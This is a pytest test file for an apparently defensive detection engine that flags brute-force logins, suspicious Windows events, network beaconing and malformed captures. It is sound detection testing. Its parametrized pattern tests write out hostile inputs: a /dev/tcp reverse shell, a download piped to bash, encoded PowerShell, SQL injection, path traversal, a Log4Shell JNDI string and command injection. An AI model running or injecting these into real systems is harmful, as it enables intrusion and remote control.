"""Tests for the detection engine and the parsers it relies on."""

from __future__ import annotations

import json
import struct

import pytest

from sentinel.core.database import init_database
from sentinel.modules.detection import RULES, DetectionService, detect_in_events
from sentinel.modules.detection.common import densest_window, entropy
from sentinel.modules.detection.demo import ATTACKER, VICTIM, write_demo_evidence
from sentinel.modules.detection.network_rules import _beacon, registered_domain
from sentinel.modules.detection.patterns import match_command, match_web_attack
from sentinel.modules.logs.importer import LogImporter
from sentinel.modules.logs.preset import build_default_registry
from sentinel.modules.network.pcap_parser import PcapParser


@pytest.fixture
def db(tmp_path):
    path = tmp_path / "sentinel.db"
    init_database(path)
    return path


def _row(i, message="", **kw):
    base = dict.fromkeys(
        ("timestamp", "source", "event_type", "event_id", "source_ip", "username", "hostname", "source_specific")
    )
    return {**base, "id": i, "line_number": i, "message": message, **kw}


def _rules(findings):
    return {f.detection_rule for f in findings}


# ------------------------------------------------------------------ #
# End to end on demo evidence
# ------------------------------------------------------------------ #
def test_demo_logs_trigger_expected_rules(db, tmp_path):
    logs, _ = write_demo_evidence(tmp_path / "demo")
    importer = LogImporter(build_default_registry(), db)
    for path in logs:
        importer.import_file(path)
    service = DetectionService(db)
    found = service.scan_logs()
    assert _rules(found) == {
        "SEN-L001", "SEN-L002", "SEN-L003", "SEN-L004", "SEN-L005",
        "SEN-L006", "SEN-L007", "SEN-L010", "SEN-L011", "SEN-L015",
    }
    compromise = next(f for f in found if f.detection_rule == "SEN-L003")
    assert compromise.severity == "critical"
    assert compromise.source_ip == ATTACKER
    assert compromise.observed_data["failed_before_success"] == 25
    # Ordinary traffic must not be reported.
    assert not any("192.0.2." in f.title or "10.0.0.5" in f.title for f in found)


def test_demo_capture_triggers_expected_rules(db, tmp_path):
    _, capture = write_demo_evidence(tmp_path / "demo")
    result = PcapParser().parse(capture)
    assert result.diagnostics == []
    found = DetectionService(db).scan_capture(result, str(capture), "hash")
    assert _rules(found) == {
        "SEN-N001", "SEN-N004", "SEN-N005", "SEN-N007", "SEN-N008", "SEN-L004", "SEN-L006",
    }
    scan = next(f for f in found if f.detection_rule == "SEN-N001")
    assert (scan.source_ip, scan.observed_data["port_count"]) == (ATTACKER, 60)
    beacon = next(f for f in found if f.detection_rule == "SEN-N004")
    assert 55 < beacon.observed_data["interval_seconds"] < 65
    # The password itself is never kept.
    assert "not-a-real-password" not in json.dumps([f.to_dict() for f in found])


def test_rescan_keeps_review_status_and_adds_no_duplicates(db, tmp_path):
    logs, _ = write_demo_evidence(tmp_path / "demo")
    LogImporter(build_default_registry(), db).import_file(logs[0])
    service = DetectionService(db)
    first = service.scan_logs()
    service.set_status(first[0].finding_id, "confirmed")
    service.scan_logs()
    stored = service.list_findings()
    assert len(stored) == len(first)
    assert {r["status"] for r in stored if r["finding_id"] == first[0].finding_id} == {"confirmed"}
    assert stored[0]["severity"] == "critical"
    with pytest.raises(ValueError):
        service.set_status(first[0].finding_id, "nonsense")


# ------------------------------------------------------------------ #
# Log rules
# ------------------------------------------------------------------ #
def test_a_few_typos_are_not_brute_force():
    rows = [_row(i, f"Failed password for alice from 10.0.0.5 port {i} ssh2") for i in range(1, 4)]
    rows.append(_row(4, "Accepted password for alice from 10.0.0.5 port 9 ssh2"))
    assert detect_in_events(rows, scope="x") == []


def test_slow_failures_stay_below_the_window():
    rows = [
        _row(i, "Failed password for alice from 10.0.0.5 port 1 ssh2", timestamp=f"2026-01-{i:02d}T00:00:00Z")
        for i in range(1, 21)
    ]
    assert detect_in_events(rows, scope="x") == []


def test_repeated_message_lines_are_counted():
    text = "message repeated 9 times: [ Failed password for root from 203.0.113.9 port 1 ssh2]"
    found = detect_in_events([_row(1, text)], scope="x")
    assert found[0].observed_data["failed_logins"] == 9


def test_sensitivity_changes_threshold():
    rows = [_row(i, f"Failed password for bob from 203.0.113.9 port {i} ssh2") for i in range(1, 7)]
    assert detect_in_events(rows, scope="x", sensitivity="normal") == []
    assert _rules(detect_in_events(rows, scope="x", sensitivity="high")) == {"SEN-L001"}


def test_windows_events():
    failed = [_row(i, event_id="4625", source="Security", source_ip="203.0.113.9", username="admin") for i in range(1, 12)]
    rows = [
        *failed,
        _row(20, event_id="4624", source="Security", source_ip="203.0.113.9", username="admin"),
        _row(21, event_id="1102", source="Security"),
        _row(22, event_id="7045", source="System", source_specific=json.dumps({"ServiceName": "evil", "ImagePath": "C:\\x.exe"})),
        _row(23, event_id="7045", source="Application"),  # same number, unrelated channel
    ]
    found = detect_in_events(rows, scope="x")
    assert sorted(f.detection_rule for f in found) == ["SEN-L001", "SEN-L003", "SEN-L008", "SEN-L012"]
    assert any(f.title == "New service installed: evil" for f in found)


def test_windows_xml_logon_address_is_read(tmp_path):
    xml = tmp_path / "e.xml"
    xml.write_text(
        '<Events xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><Event><System><EventID>4625</EventID>'
        '<Channel>Security</Channel></System><EventData><Data Name="TargetUserName">bob</Data>'
        '<Data Name="IpAddress">203.0.113.9</Data></EventData></Event></Events>',
        encoding="utf-8",
    )
    event = build_default_registry().parse_file(xml).events[0]
    assert (event.source_ip, event.username) == ("203.0.113.9", "bob")


@pytest.mark.parametrize(
    "request_text, expected",
    [
        ("/a?id=1%2527%20UNION%20SELECT%201", "SQL injection"),
        ("/a?id=1 or 1=1", "SQL injection"),
        ("/a?f=../../../etc/passwd", "Path traversal"),
        ("/a?q=<script>x</script>", "Cross-site scripting"),
        ("/${jndi:ldap://x}", "Log4Shell / JNDI injection"),
        ("/a?ip=1;cat /x", "Command injection"),
        ("/.git/config", "Sensitive file probe"),
    ],
)
def test_web_attack_patterns(request_text, expected):
    assert match_web_attack(request_text)[0] == expected


@pytest.mark.parametrize(
    "request_text",
    ["/", "/search?q=black+and+white", "/shop?size=1&color=2", "/blog/union-station", "/docs/environment", "/a?next=/home;v=2"],
)
def test_ordinary_requests_are_not_attacks(request_text):
    assert match_web_attack(request_text) is None


def test_command_patterns():
    assert match_command("powershell -nop -enc VwByAGkAdABlAC0ASABvAHMAdAA=")[0] == "Encoded PowerShell command"
    assert match_command("curl http://x.test/a.sh | bash")[0] == "Download piped to a shell"
    assert match_command("bash -i >& /dev/tcp/192.0.2.1/9 0>&1")[0] == "Reverse shell"
    for normal in ("powershell -ExecutionPolicy Bypass -File backup.ps1", "curl https://x.test -o f", "vssadmin list shadows"):
        assert match_command(normal) is None


# ------------------------------------------------------------------ #
# Network helpers and parser
# ------------------------------------------------------------------ #
def test_beacon_needs_regular_intervals():
    assert _beacon([i * 60.0 for i in range(10)], 8)[0] == 60
    assert _beacon([0, 5, 90, 95, 300, 420, 421, 900, 1500, 1510], 8) is None
    assert _beacon([0, 60, 120], 8) is None


def test_small_helpers():
    assert registered_domain("a.b.example.co.uk") == "example.co.uk"
    assert registered_domain("x.example.com") == "example.com"
    assert densest_window([0, 1, 2, 100], 10) == 3
    assert entropy("aaaa") == 0
    assert all(rule.technique.startswith("T") for rule in RULES.values())


def _frame(ethertype: bytes, body: bytes) -> bytes:
    return bytes(12) + ethertype + body


def _pcap(frames, magic=0xA1B2C3D4, endian="<"):
    out = struct.pack(endian + "IHHiIII", magic, 2, 4, 0, 0, 65535, 1)
    for f in frames:
        out += struct.pack(endian + "IIII", 100, 500_000_000 if magic == 0xA1B23C4D else 500_000, len(f), len(f)) + f
    return out


def _udp_dns(flags: int) -> bytes:
    dns = struct.pack("!HHHHHH", 1, flags, 1, 0, 0, 0) + b"\x01a\x04test\x00\x00\x1c\x00\x01"
    udp = struct.pack("!HHHH", 1000, 53, 8 + len(dns), 0) + dns
    return struct.pack("!IHBB", 0x60000000, len(udp), 17, 64) + bytes(15) + b"\x01" + bytes(15) + b"\x02" + udp


def test_ipv6_vlan_and_dns_replies(tmp_path):
    path = tmp_path / "a.pcap"
    vlan = _frame(b"\x81\x00", b"\x00\x05\x86\xdd" + _udp_dns(0x0100))
    path.write_bytes(_pcap([vlan, _frame(b"\x86\xdd", _udp_dns(0x8180))]))
    result = PcapParser().parse(path)
    assert result.packet_count == 2
    assert (result.packets[0].src_ip, result.packets[0].dst_ip) == ("::1", "::2")
    assert [(q["query_name"], q["query_type"]) for q in result.dns_queries] == [("a.test", "AAAA")]


@pytest.mark.parametrize("endian", ["<", ">"])
def test_nanosecond_pcap(tmp_path, endian):
    path = tmp_path / "a.pcap"
    path.write_bytes(_pcap([_frame(b"\x86\xdd", _udp_dns(0x0100))], magic=0xA1B23C4D, endian=endian))
    assert PcapParser().parse(path).packets[0].epoch == pytest.approx(100.5)


@pytest.mark.parametrize("endian", ["<", ">"])
def test_pcapng(tmp_path, endian):
    def block(kind, body):
        body += bytes(-len(body) % 4)
        size = struct.pack(endian + "I", len(body) + 12)
        return struct.pack(endian + "I", kind) + size + body + size

    frame = _frame(b"\x86\xdd", _udp_dns(0x0100))
    options = struct.pack(endian + "HHB3x", 9, 1, 3) + bytes(4)  # millisecond clock
    data = block(0x0A0D0D0A, struct.pack(endian + "IHHq", 0x1A2B3C4D, 1, 0, -1))
    data += block(1, struct.pack(endian + "HHI", 1, 0, 0) + options)
    data += block(6, struct.pack(endian + "IIIII", 0, 0, 5000, len(frame), len(frame)) + frame)
    path = tmp_path / "a.pcapng"
    path.write_bytes(data)
    result = PcapParser().parse(path)
    assert result.packets[0].epoch == pytest.approx(5.0)
    assert result.dns_queries[0]["query_name"] == "a.test"
    path.write_bytes(data[:-10])
    assert PcapParser().parse(path).diagnostics


def test_tls_server_name():
    name = b"secure.example"
    sni = struct.pack("!HBH", len(name) + 3, 0, len(name)) + name
    extensions = struct.pack("!HH", 0, len(sni)) + sni
    hello = b"\x03\x03" + bytes(32) + b"\x00" + b"\x00\x02\x13\x01" + b"\x01\x00" + struct.pack("!H", len(extensions)) + extensions
    record = b"\x16\x03\x01" + struct.pack("!H", len(hello) + 4) + b"\x01" + len(hello).to_bytes(3, "big") + hello
    assert PcapParser._extract_sni(record) == "secure.example"
    for cut in range(len(record)):
        PcapParser._extract_sni(record[:cut])  # truncated input must not raise
    assert VICTIM
